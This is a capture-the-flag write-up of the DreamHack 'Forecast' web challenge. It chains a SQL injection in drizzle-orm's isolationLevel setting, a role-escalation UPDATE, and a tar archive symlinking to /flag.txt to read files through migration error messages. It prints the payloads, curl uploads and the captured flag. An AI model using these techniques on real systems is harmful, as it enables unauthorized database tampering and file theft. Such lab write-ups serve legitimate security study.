---
title: "DreamHack: Forecast"
date: 2026-11-25 12:00:00 +0700
categories: [CTF Writeup, Web]
tags: [DreamHack, Node.js, MariaDB, SQL Injection, Symlink]
---

[DreamHack challenge 3060](https://dreamhack.io/wargame/challenges/3060) · [Challenge source code](/assets/files/forecast-source.zip)

## Description
It always rains twice.

`forecast` is a small Express + MariaDB 11 service. It uses `drizzle-orm` with the `mysql2` driver. My goal is to read `/flag.txt` on the server.

`/signup` , `/login`, `/me`(show your account's information), `/reports/run` (queue a report job).

## gate 0x01 — SQL injection in the `isolationLevel`

`index.js`:
```js
app.post('/reports/run', requireAuth, async (req, res) => {
    const { consistency } = req.body ?? {}
    if (typeof consistency !== 'string') {
        return res.status(400).json({ error: 'consistency must be a string' })
    }

    try {
        await db.transaction(async (tx) => {
            await tx.execute(
                sql`INSERT INTO report_jobs (account_id, status) VALUES (${req.account.id}, 'queued')`
            )
        }, /** @type {any} */ ({ isolationLevel: consistency }))
    } catch (e) {
        return res.status(500).json({ error: String(e.message ?? e) })
    }
    res.json({ ok: true })
})
```

At first, I actually don't know how the `transaction()` function works. So let's dig into this function. (from `node_modules/drizzle-orm/mysql2/session.js`)

```js
async transaction(transaction, config) {
	...
	const tx = new MySql2Transaction(this.dialect, session, this.schema, 0, this.mode);
	if (config) {
	  const setTransactionConfigSql = this.getSetTransactionSQL(config);
	  // setTransactionConfigSql = import_sql.sql`set transaction isolation level ${config.isolationLevel}`
      if (setTransactionConfigSql) {
        await tx.execute(setTransactionConfigSql); // execute sql query
      }
	  ...
	} else {
	  await tx.execute(sql`begin`); // start a transaction
	}
	try {
	  const result = await transaction(tx); // transaction() function in this line is argument passed from db.transaction()
	  await tx.execute(sql`commit`);
	  return result;
	}
	...
}
```

(from `node_modules/drizzle-orm/mysql-core/session.js`)
```js
getSetTransactionSQL(config) {
    const parts = [];
    if (config.isolationLevel) { //config has this property
      parts.push(`isolation level ${config.isolationLevel}`);
    }
    return parts.length ? import_sql.sql`set transaction ${import_sql.sql.raw(parts.join(" "))}` : void 0;
  }
```
`InnoDB` offers all four [transaction isolation levels](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html) described by the SQL:1992 standard: [`READ UNCOMMITTED`](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html#isolevel_read-uncommitted), [`READ COMMITTED`](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html#isolevel_read-committed), [`REPEATABLE READ`](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html#isolevel_repeatable-read), and [`SERIALIZABLE`](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html#isolevel_serializable).
> **Note:** The default isolation level for `InnoDB` is [`REPEATABLE READ`](https://dev.mysql.com/doc/refman/8.4/en/innodb-transaction-isolation-levels.html#isolevel_repeatable-read).

So we know that the `transaction()` function receives a function and an object. But there is no validation for the object, and moreover this function allows it to execute a query built from untrusted data -> SQL injection.

No validation for `consistency`. `config` is an object and its value is `{ isolationLevel: consistency }`.  `getSetTransactionSQL(config)` returns a SQL query if the `isolationLevel` property of `config` exists, then executes this SQL query -> **SQL injection**.
`set transaction isolation level INJECTED`

The MySQL connection in `index.js` is created with `multipleStatements: true`, so I can put a `;` in my payload and run a second query.

### Why `serializable`?

My value is pasted into `set transaction isolation level <value>`, and MariaDB runs the two statements one by one. If the first statement is broken, the request fails before my second query runs -> I always get a 500 and I cannot see the difference between true and false.

So the first statement must still be valid SQL, and MariaDB only accepts the four levels above. My payload has to start with one of them. I pick `serializable` because it is a single word, but the other three work the same way.

One more good point: `set transaction` without `global` or `session` only applies to the next transaction. So my payload does not change the database permanently.

### Boolean oracle

payload: `serializable; SELECT IF((CONDITION), 1, (SELECT table_name FROM information_schema.tables))`

![Boolean oracle response when the condition is true](/assets/img/dreamhack-forecast/Screenshot%202026-11-24%20at%2021.31.08.png)

![Boolean oracle response when the condition is false](/assets/img/dreamhack-forecast/Screenshot%202026-11-24%20at%2021.31.37.png)

If the condition is true, the server answers `{"ok":true}`. If the condition is false, the subquery returns more than one row, so the query fails and the server answers `Failed query: set transaction isolation level serializable; SELECT IF(...)`. So I have a boolean oracle for blind SQL injection.

### Change my role to operator

So I can make use of this vulnerability to change my account's role. I set the role of my account to operator.
payload: `serializable; UPDATE accounts SET role='operator' WHERE id=3`

![Account role updated to operator](/assets/img/dreamhack-forecast/Screenshot%202026-11-24%20at%2021.45.58.png)

(`id` is taken from `GET /me`)
The role is read from the database on every request, so my old token becomes an operator token right away. I don't need to log in again.

### A dead end: LOAD DATA

At first, I intended to dump the data of `flag.txt` using the blind SQL injection technique.
So I tried to load the flag's value into the `sessions` table to make it easy to dump data.
![MariaDB skipped the LOAD DATA row because the target table constraints were not satisfied](/assets/img/dreamhack-forecast/Screenshot%202026-11-25%20at%2019.33.41.png)
It doesn't work. The statement runs, but MariaDB answers `Skipped: 1`, so no row is inserted: `LOAD DATA` only fills the `token` column, while `sessions.account_id` is `NOT NULL` and has a foreign key to `accounts(id)`.

## gate 0x02 — From migration runner to file read

This service also has 2 functions for the operator account:
`POST /admin/upload-release`: allows me to send a compressed file with the `.tar.gz` file extension, then decompresses this and saves it to `/srv/releases`
`POST /admin/deploy-release`: reads, then executes the `.sql` files that are listed in `/srv/releases/meta/_journal.json`.

### `/admin/upload-release`

```js
try {
	await tar.x({ file: req.file.path, cwd: RELEASES_FOLDER })
	res.json({ ok: true })
} catch (e) {
	res.status(500).json({ error: String(e.message ?? e) })
} finally {
	try { fs.unlinkSync(req.file.path) } catch {} // remove file in the temporary folder
}
```

After uploading the compressed file with the file extension `.tar.gz`, this file is saved in the temporary upload folder on the server, then `tar.x()` extracts it into `/srv/releases`, and after that the file in the temporary upload folder is removed.

`tar.x({ file: req.file.path, cwd: "/srv/releases" })`
```js
module.exports = (opt_, files, cb) => {
  ...
  const opt = hlo(opt_) // opt = { file:req.file.path,cwd:'/srv/releases'}
  ...
  return opt.file && opt.sync ? extractFileSync(opt)
    : opt.file ? extractFile(opt, cb)
    : opt.sync ? extractSync(opt)
    : extract(opt)
  // return extractFile(opt)
}

const extractFile = (opt, cb) => {
  const u = new Unpack(opt)
  const readSize = opt.maxReadSize || 16 * 1024 * 1024

  const file = opt.file
  const p = new Promise((resolve, reject) => {
    u.on('error', reject)
    u.on('close', resolve)

    // This trades a zero-byte read() syscall for a stat
    // However, it will usually result in less memory allocation
    fs.stat(file, (er, stat) => { // stat the file to get its size (and reject if it does not exist)
      if (er) {
        reject(er)
      } else {
        const stream = new fsm.ReadStream(file, {
          readSize: readSize,
          size: stat.size,
        })
        stream.on('error', reject)
        stream.pipe(u)
      }
    })
  })
  return cb ? p.then(cb, cb) : p
}
```

### `/admin/deploy-release`

```js
try {
	await migrate(db, { migrationsFolder: RELEASES_FOLDER })
	res.json({ ok: true })
} catch (e) {
	res.status(500).json({ error: String(e.message ?? e) })
}
```
The `/admin/deploy-release` route reads the `.sql` files listed in `meta/_journal.json` in the releases folder after the uploaded file is decompressed, pushes their content into an array, then executes these queries. There is no validation of the file content.

```js
async function migrate(db, config) {
  const migrations = readMigrationFiles(config);
  await db.dialect.migrate(migrations, db.session, config);
}
```

`readMigrationFiles()` reads the content of the files whose names are in the `tag` property of `/srv/releases/meta/_journal.json`.
```js
function readMigrationFiles(config) {
  const migrationFolderTo = config.migrationsFolder;
  const migrationQueries = [];
  const journalPath = `${migrationFolderTo}/meta/_journal.json`;
  if (!import_node_fs.default.existsSync(journalPath)) {
    throw new Error(`Can't find meta/_journal.json file`);
  }
  const journalAsString = import_node_fs.default.readFileSync(`${migrationFolderTo}/meta/_journal.json`).toString();
  const journal = JSON.parse(journalAsString);
  for (const journalEntry of journal.entries) {
    const migrationPath = `${migrationFolderTo}/${journalEntry.tag}.sql`;
    try {
      const query = import_node_fs.default.readFileSync(`${migrationFolderTo}/${journalEntry.tag}.sql`).toString();
      const result = query.split("--> statement-breakpoint").map((it) => {
        return it;
      });
      migrationQueries.push({
        sql: result,
        bps: journalEntry.breakpoints,
        folderMillis: journalEntry.when,
        hash: import_node_crypto.default.createHash("sha256").update(query).digest("hex")
      });
    } catch {
      throw new Error(`No file ${migrationPath} found in ${migrationFolderTo} folder`);
    }
  }
  return migrationQueries;
}
```

After reading all the `.sql` files from the journal, the server executes all of them.

```js
async migrate(migrations, session, config) {
	...
	await session.transaction(async (tx) => {
		for (const migration of migrations) {
			if (
				!lastDbMigration
				|| Number(lastDbMigration.created_at) < migration.folderMillis
			) {
				for (const stmt of migration.sql) {
					await tx.execute(sql.raw(stmt)); //<-- execute
				}
				...
```
This function also makes a transaction, like the `/reports/run` route.
-> What comes up in my mind is that instead of leaking the flag into the `sessions` table, I can leak the content of a `.sql` file. Because if the query gets an error, it will show the query. -> successful exploit.
The content of the `.sql` file is executed with `sql.raw(stmt)`, so if the content is not valid SQL, the server answers `Failed query: <content of the file>`. That is my file read primitive.

## gate 0x03 — A symbolic link inside the release pack

How to read the file `/flag.txt`?

I found a great attack that uses symbolic links in the operating system and file compression.
 [zip symlink attack](https://blogs.night-wolf.io/zip-symlink-attack)
 [hackmd note](https://hackmd.io/@Nightcore/H1TtxG9YT)
 If we upload a `.sql` file which is a symbolic link to `/flag.txt` -> the content of the `.sql` file is the content of `/flag.txt`.
 `tar` keeps the symlink entry when it extracts, and `readMigrationFiles()` uses `fs.readFileSync()`, which follows the link.

### Put my file into the journal

The next problem is that `readMigrationFiles()` only reads the files which exist in the `tag` property in `_journal.json` -> we need to add our uploaded `.sql` file to the journal to make the server read it.
`_journal.json` is placed in `/srv/releases/meta`, and `/srv/releases` is the folder where the upload is extracted. So we can overwrite the `meta` folder to edit `_journal.json`.

We need to create 2 folders: `meta` (containing `_journal.json`) and `pwned` (containing the `.sql` file).

```
├── meta
│   └── _journal.json
├── pwned
│   └── flag_leaked.sql -> /flag.txt
```

`cd` to the `pwned` folder, then use the `ln -s /flag.txt ./flag_leaked.sql` command to create a symbolic link from `flag_leaked.sql` to `/flag.txt`.

`_journal.json`
```json
{
  "version": "5",
  "dialect": "mysql",
  "entries": [
    {
      "idx": 0,
      "version": "5",
      "when": 1700000000000,
      "tag": "pwned/flag_leaked",
      "breakpoints": true
    }
  ]
}
```
The `tag` can contain a subfolder, so `pwned/flag_leaked` points to `/srv/releases/pwned/flag_leaked.sql`. I set a big `when` value because the server only runs a migration when its `when` is bigger than the last applied one.

### Upload and deploy

Then use `tar -czvf filename.tar.gz ./filename` to compress the folder. I made two archives, `pwned.tar.gz` and `meta.tar.gz`, and uploaded them one by one.

After the preparation is complete, I used `cURL` to `POST` the files.

```
curl 'http://host3.dreamhack.games:24342/admin/upload-release' \
-H 'Authorization: Bearer OPERATOR_TOKEN' \
-F 'pack=@./pwned.tar.gz'
```

```
curl 'http://host3.dreamhack.games:24342/admin/upload-release' \
-H 'Authorization: Bearer OPERATOR_TOKEN' \
-F 'pack=@./meta.tar.gz'
```

At the end, `POST /admin/deploy-release` to get the `flag`. The response is a 500 error with `Failed query: DH{...}`, because the flag is not valid SQL.

## Flag

![Flag returned in the deployment error response](/assets/img/dreamhack-forecast/Screenshot%202026-11-25%20at%2014.43.53.png)

`flag = DH{K3pXm9vQ2rT8nJyL5wHb4FcZsA7gPdM6eR1uVqN0xBiYoCk:BGXE66J4suOqFuDLX43Rvg==}`

## Files

- [Crafted release archive (pwned.tar.gz)](/assets/files/forecast-pwned.tar.gz)
- [Crafted migration metadata (meta.tar.gz)](/assets/files/forecast-meta.tar.gz)

The pwned.tar.gz archive intentionally contains a symbolic link to /flag.txt; use it only in the DreamHack challenge environment.
